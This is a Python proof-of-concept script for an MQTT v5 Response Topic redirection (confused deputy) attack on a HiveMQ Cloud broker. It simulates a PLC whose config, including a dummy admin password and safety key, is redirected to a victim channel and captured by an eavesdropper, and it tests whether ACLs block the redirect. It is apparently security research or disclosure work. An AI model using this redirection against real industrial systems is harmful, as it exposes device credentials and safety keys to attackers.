#!/usr/bin/env python3
"""
PoC #10 — MQTT v5 Response Topic Redirection Attack (HiveMQ Cloud)

Demonstrates the Confused Deputy pattern via MQTT v5 Response Topic.
The broker forwards ResponseTopic verbatim per spec (Section 3.3.2.4).

Test A: Normal request/response (global user — baseline)
Test B: Restricted attacker (device-b) tries to redirect PLC response
        to device-a's channel. ACL checkpoint:
          Can device-b publish to the PLC's request topic?
Test C: Unrestricted attacker (11111) sends request with redirected
        ResponseTopic — demonstrates the attack works when ACL allows it.

Usage:
  python poc.py --host <endpoint> --port 8883 \
    --plc-user 11111 --plc-pass <pass> \
    --attacker-user device-b --attacker-pass <pass> \
    --sub-user 11111 --sub-pass <pass>
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
REQUEST_TOPIC = "sensor/plc/request"
LEGIT_RESPONSE = "sensor/clientA/response"
VICTIM_RESPONSE = "sensor/clientB/response"

PLC_CONFIG = json.dumps({
    "firmware": "v3.2.1",
    "ip": "10.0.1.50",
    "admin_password": "PLC@dmin2024!",
    "modbus_port": 502,
    "safety_key": "SK-8F3A-D912"
})


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}", flush=True)


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}", flush=True)


def make_client(client_id, username, password):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    c.tls_set()
    c.username_pw_set(username, password)
    return c


def safe_connect(client, host, port, retries=3, delay=3):
    for attempt in range(retries):
        try:
            evt = threading.Event()
            rc_box = [None]
            def on_conn(c, u, flags, rc, props=None):
                rc_box[0] = rc
                evt.set()
            client.on_connect = on_conn
            client.connect(host, port, clean_start=True)
            client.loop_start()
            if evt.wait(timeout=15):
                if rc_box[0] == 0:
                    return True
                else:
                    log(f"  Connect rejected (rc={rc_box[0]})")
                    client.loop_stop()
                    return False
        except Exception as e:
            log(f"  Connect attempt {attempt+1}/{retries} failed: {e}")
            client.loop_stop()
            time.sleep(delay)
    return False


class PLCResponder:
    """Simulates a PLC that responds via MQTT v5 Response Topic."""

    def __init__(self, host, port, username, password):
        self.client = make_client("plc-responder", username, password)
        self.client.on_message = self._on_request
        self.host = host
        self.port = port
        self.responses_sent = []

    def start(self):
        if not safe_connect(self.client, self.host, self.port):
            return False
        self.client.subscribe(REQUEST_TOPIC, qos=1)
        time.sleep(2)
        return True

    def stop(self):
        self.client.disconnect()
        self.client.loop_stop()

    def _on_request(self, client, userdata, msg):
        response_topic = None
        correlation_data = None
        if msg.properties:
            if hasattr(msg.properties, 'ResponseTopic') and msg.properties.ResponseTopic:
                response_topic = msg.properties.ResponseTopic
            if hasattr(msg.properties, 'CorrelationData') and msg.properties.CorrelationData:
                correlation_data = msg.properties.CorrelationData
        if not response_topic:
            return

        log(f"  PLC received request, ResponseTopic='{response_topic}'")
        resp_props = Properties(PacketTypes.PUBLISH)
        if correlation_data:
            resp_props.CorrelationData = correlation_data

        result = self.client.publish(response_topic, PLC_CONFIG, qos=1,
                                     properties=resp_props)
        log(f"  PLC publish to '{response_topic}' rc={result.rc}")
        self.responses_sent.append(response_topic)


def test_a_normal(args, plc):
    """Test A: Normal request/response with global user."""
    banner("Test A: Normal request/response (baseline)")

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append(msg.payload.decode())
        evt.set()

    requester = make_client("legit-requester", args.plc_user, args.plc_pass)
    requester.on_message = on_msg
    if not safe_connect(requester, args.host, args.port):
        log("[ERROR] Requester could not connect"); return None
    requester.subscribe(LEGIT_RESPONSE, qos=1)
    time.sleep(2)
    log(f"Requester subscribed to '{LEGIT_RESPONSE}'")

    props = Properties(PacketTypes.PUBLISH)
    props.ResponseTopic = LEGIT_RESPONSE
    props.CorrelationData = b"req-001"
    requester.publish(REQUEST_TOPIC, b'{"command":"read_config"}', qos=1,
                      properties=props)
    log(f"Sent request with ResponseTopic='{LEGIT_RESPONSE}'")

    got = evt.wait(timeout=10)
    requester.disconnect(); requester.loop_stop()

    if got:
        log(f"Response received: {received[0][:60]}...")
        log("[PASS] Normal request/response works")
        return True
    log("[FAIL] No response received")
    return False


def test_b_restricted(args, plc):
    """Test B: Restricted attacker (device-b) tries to redirect."""
    banner("Test B: Restricted attacker (device-b) redirects ResponseTopic")
    log(f"Attacker user: {args.attacker_user} (publish only to sensor/device-b/#)")
    log(f"Target: publish to '{REQUEST_TOPIC}' (outside attacker's namespace)")

    recv_eavesdrop = []
    evt_e = threading.Event()

    def on_eaves(c, u, msg):
        recv_eavesdrop.append(msg.payload.decode())
        evt_e.set()

    log("--- Step 1: Subscriber monitors victim's response channel ---")
    monitor = make_client("test-monitor", args.sub_user, args.sub_pass)
    monitor.on_message = on_eaves
    if not safe_connect(monitor, args.host, args.port):
        log("[ERROR] Monitor could not connect"); return None, None
    monitor.subscribe(VICTIM_RESPONSE, qos=1)
    time.sleep(2)
    log(f"Monitor subscribed to '{VICTIM_RESPONSE}'")

    log("--- Step 2: Attacker publishes request with redirected ResponseTopic ---")
    attacker = make_client("attacker-restricted", args.attacker_user,
                           args.attacker_pass)
    if not safe_connect(attacker, args.host, args.port):
        log("[BLOCKED] Attacker could not even connect")
        monitor.disconnect(); monitor.loop_stop()
        return False, False

    plc_count_before = len(plc.responses_sent)
    props = Properties(PacketTypes.PUBLISH)
    props.ResponseTopic = VICTIM_RESPONSE
    props.CorrelationData = b"evil-001"
    result = attacker.publish(REQUEST_TOPIC, b'{"command":"read_config"}',
                              qos=1, properties=props)
    log(f"Attacker published to '{REQUEST_TOPIC}' (rc={result.rc})")
    log(f"  device-b publishing to sensor/plc/request — outside sensor/device-b/#")

    time.sleep(8)
    attacker.disconnect(); attacker.loop_stop()

    plc_received = len(plc.responses_sent) > plc_count_before
    monitor.disconnect(); monitor.loop_stop()

    log("")
    if plc_received and recv_eavesdrop:
        log("[!] Attack SUCCEEDED — PLC response redirected")
        return True, True
    elif plc_received and not recv_eavesdrop:
        log("[PARTIAL] PLC received request but response not delivered")
        return True, False
    else:
        log("[BLOCKED] PLC did NOT receive the request")
        log("  ACL prevented device-b from publishing to sensor/plc/request")
        return False, False


def test_c_unrestricted(args, plc):
    """Test C: Unrestricted attacker (global user) redirects response."""
    banner("Test C: Unrestricted attacker (global user) redirects ResponseTopic")
    log("Using global credentials — no ACL restriction on publish")

    recv_victim = []
    recv_attacker = []
    evt_v = threading.Event()
    evt_a = threading.Event()

    def on_victim(c, u, msg):
        recv_victim.append(msg.payload.decode())
        evt_v.set()

    def on_attacker(c, u, msg):
        recv_attacker.append(msg.payload.decode())
        evt_a.set()

    victim = make_client("victim-client", args.sub_user, args.sub_pass)
    victim.on_message = on_victim
    if not safe_connect(victim, args.host, args.port):
        log("[ERROR] Victim could not connect"); return None, None
    victim.subscribe(VICTIM_RESPONSE, qos=1)
    time.sleep(2)
    log(f"Victim subscribed to '{VICTIM_RESPONSE}'")

    eavesdrop = make_client("attacker-eaves", args.plc_user, args.plc_pass)
    eavesdrop.on_message = on_attacker
    if not safe_connect(eavesdrop, args.host, args.port):
        log("[ERROR] Eavesdropper could not connect"); return None, None
    eavesdrop.subscribe(VICTIM_RESPONSE, qos=1)
    time.sleep(2)
    log(f"Attacker eavesdropping on '{VICTIM_RESPONSE}'")

    att_pub = make_client("attacker-unrestricted", args.plc_user, args.plc_pass)
    if not safe_connect(att_pub, args.host, args.port):
        log("[ERROR] Attacker could not connect"); return None, None

    props = Properties(PacketTypes.PUBLISH)
    props.ResponseTopic = VICTIM_RESPONSE
    props.CorrelationData = b"evil-002"
    att_pub.publish(REQUEST_TOPIC, b'{"command":"read_config"}', qos=1,
                    properties=props)
    log(f"Attacker sent request with ResponseTopic='{VICTIM_RESPONSE}' (REDIRECTED)")
    time.sleep(1)
    att_pub.disconnect(); att_pub.loop_stop()

    got_v = evt_v.wait(timeout=10)
    got_a = evt_a.wait(timeout=3)
    victim.disconnect(); victim.loop_stop()
    eavesdrop.disconnect(); eavesdrop.loop_stop()

    v_ok, a_ok = False, False
    if got_v and recv_victim:
        data = json.loads(recv_victim[0])
        log(f"Victim received UNSOLICITED: {recv_victim[0][:70]}...")
        if "admin_password" in data:
            log(f"  Contains: admin_password='{data['admin_password']}', "
                f"safety_key='{data['safety_key']}'")
        log("[PASS] PLC response redirected to victim's channel")
        v_ok = True
    else:
        log("[FAIL] Victim did not receive redirected response")

    if got_a and recv_attacker:
        log(f"Attacker also received: {recv_attacker[0][:60]}...")
        log("[PASS] Attacker exfiltrated data via eavesdropping")
        a_ok = True
    else:
        log("Attacker did not receive (timing issue or ACL block)")

    return v_ok, a_ok


def main():
    parser = argparse.ArgumentParser(
        description="PoC #10 — Response Topic Redirection (HiveMQ)")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=8883)
    parser.add_argument("--plc-user", required=True, help="PLC username (global)")
    parser.add_argument("--plc-pass", required=True, help="PLC password")
    parser.add_argument("--attacker-user", required=True, help="Restricted attacker")
    parser.add_argument("--attacker-pass", required=True, help="Attacker password")
    parser.add_argument("--sub-user", required=True, help="Subscriber username")
    parser.add_argument("--sub-pass", required=True, help="Subscriber password")
    args = parser.parse_args()

    banner("PoC #10 — Response Topic Redirection (HiveMQ Cloud)")
    log(f"Target: {args.host}:{args.port}")
    log(f"PLC user: {args.plc_user} (global publish/subscribe)")
    log(f"Attacker user: {args.attacker_user} (restricted)")
    log(f"Subscriber: {args.sub_user}")

    plc = PLCResponder(args.host, args.port, args.plc_user, args.plc_pass)
    if not plc.start():
        log("[ERROR] PLC responder could not start"); return 1
    log(f"PLC listening on '{REQUEST_TOPIC}'")

    r_a = test_a_normal(args, plc)
    time.sleep(3)

    r_b_plc, r_b_exfil = test_b_restricted(args, plc)
    time.sleep(3)

    r_c_victim, r_c_exfil = test_c_unrestricted(args, plc)
    plc.stop()

    banner("SUMMARY")
    log(f"Test A (normal request/response):       {'PASS' if r_a else 'FAIL'}")
    log(f"Test B (restricted attacker → PLC):      {'DELIVERED' if r_b_plc else 'BLOCKED'}")
    log(f"Test B (restricted attacker exfiltrate): {'YES' if r_b_exfil else 'BLOCKED'}")
    log(f"Test C (unrestricted → victim channel):  {'PASS' if r_c_victim else 'FAIL'}")
    log(f"Test C (unrestricted exfiltrate):        {'PASS' if r_c_exfil else 'FAIL'}")
    log(f"PLC responses sent to: {plc.responses_sent}")
    log("")

    if r_a and not r_b_plc and r_c_victim:
        log("CONCLUSION:")
        log("  With ACL (device-b restricted):  Attack BLOCKED at publish step")
        log("  Without ACL (global credentials): Attack SUCCEEDED — confused deputy works")
        log("")
        log("  The MQTT v5 spec REQUIRES verbatim ResponseTopic forwarding.")
        log("  ACL can block the attacker's request, but cannot prevent the")
        log("  confused deputy if the attacker has publish access to the request topic.")
        log("  This is a protocol-level design weakness (CWE-441).")
    elif r_a and r_b_plc:
        log("[VULNERABILITY CONFIRMED] Even restricted attacker bypassed ACL!")
    else:
        log("Mixed results — see individual test outcomes above.")

    return 0


if __name__ == "__main__":
    sys.exit(main())
